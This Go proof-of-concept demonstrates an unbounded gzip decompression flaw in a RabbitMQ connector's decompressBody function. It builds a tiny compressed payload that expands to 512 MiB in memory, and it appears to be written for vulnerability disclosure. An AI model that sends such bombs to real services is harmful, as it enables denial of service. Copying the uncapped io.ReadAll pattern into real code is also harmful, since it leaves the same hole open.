// PoC: unbounded gzip decompression in arke's decompressBody
// (internal/provider/connectors/amqp091/compression.go:90-101).
//
// The function below is a byte-for-byte copy of the production code.
// It demonstrates that a tiny gzip payload delivered in a RabbitMQ
// stream message with ApplicationProperties{"Transfer-Encoding": "gzip"}
// expands fully in memory via io.ReadAll with no size cap.
package main

import (
	"bytes"
	"compress/gzip"
	"fmt"
	"io"
)

// --- exact copy of production decompressBody ---
func decompressBody(b []byte) ([]byte, error) {
	r, err := gzip.NewReader(bytes.NewReader(b))
	if err != nil {
		return nil, err
	}
	defer r.Close()
	out, err := io.ReadAll(r)
	if err != nil {
		return nil, err
	}
	return out, nil
}

// --- end copy ---

func main() {
	// Attacker-controlled stream message body: 512 MiB of zeros,
	// gzip-compressed. Compresses to roughly 0.1% of original size.
	const original = 512 * 1024 * 1024
	var buf bytes.Buffer
	gw := gzip.NewWriter(&buf)
	chunk := make([]byte, 1<<20)
	for written := 0; written < original; written += len(chunk) {
		gw.Write(chunk)
	}
	gw.Close()

	compressed := buf.Bytes()
	fmt.Printf("compressed size on the wire: %d bytes (%.2f KiB)\n",
		len(compressed), float64(len(compressed))/1024)

	out, err := decompressBody(compressed)
	if err != nil {
		panic(err)
	}
	fmt.Printf("decompressed in arke heap:   %d bytes (%.2f MiB)\n",
		len(out), float64(len(out))/(1024*1024))
	fmt.Printf("amplification factor:        %.0fx — no size limit enforced\n",
		float64(len(out))/float64(len(compressed)))
}
